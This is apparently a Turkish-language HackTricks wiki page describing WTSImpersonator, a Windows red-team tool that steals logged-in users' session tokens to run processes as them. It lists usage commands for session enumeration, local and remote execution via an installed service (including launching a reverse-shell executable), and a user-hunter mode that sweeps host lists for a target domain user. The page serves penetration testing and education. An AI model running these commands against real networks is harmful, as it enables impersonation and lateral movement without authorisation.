# <span class="translation-source-anchor" id="wts-impersonator"></span>WTS Taklitçisi

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator**, Omri Baso tarafından geliştirilmiştir; Windows Terminal Services API'lerini, oturum açmış oturumları listelemek ve seçilen bir kullanıcının belirteciyle bir işlem başlatmak için `\\pipe\LSM_API_service` RPC adlı yönlendirilmiş iletişim noktası üzerinden kullanır. Yerel listeleme ve yürütmenin yanı sıra uzak, hizmet tabanlı iş akışlarını da destekler.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Temel işlevler

Yerel yürütme akışında aşağıdaki API dizisi kullanılır:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Modüller ve kullanım

- **Kullanıcıları listeleme:** Araç, yerel veya uzak bir ana bilgisayardaki oturumları listeleyebilir.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - Uzak bir ana bilgisayar için IP adresi veya ana bilgisayar adı belirtin:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Komutları yürütme:** `exec` ve `exec-remote` modülleri bir hizmet bağlamı gerektirir. Microsoft'un belgelerine göre `WTSQueryUserToken` işlevini çağıran işlemin `SE_TCB_NAME` ayrıcalığıyla `LocalSystem` olarak çalışması gerekir.<sup>[[2]](#references)</sup>

  - Yerel komut yürütme:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - PsExec, test için bir `LocalSystem` komut istemi başlatabilir:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Uzak komut yürütme:** Uzak mod, PsExec'e benzer bir iş akışında hedefte bir hizmet oluşturur; bu nedenle söz konusu hizmeti yükleme ve başlatma hakları gerekir.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Kullanıcı arama:** `user-hunter` modülü, belirtilen kullanıcının oturumunu bulmak için bir ana bilgisayar listesini tarar ve sağlanan programı bu bağlamda yürütmeyi dener.<sup>[[1]](#references)</sup>
  - Kullanım örneği:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: `WTSQueryUserToken` işlevi](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
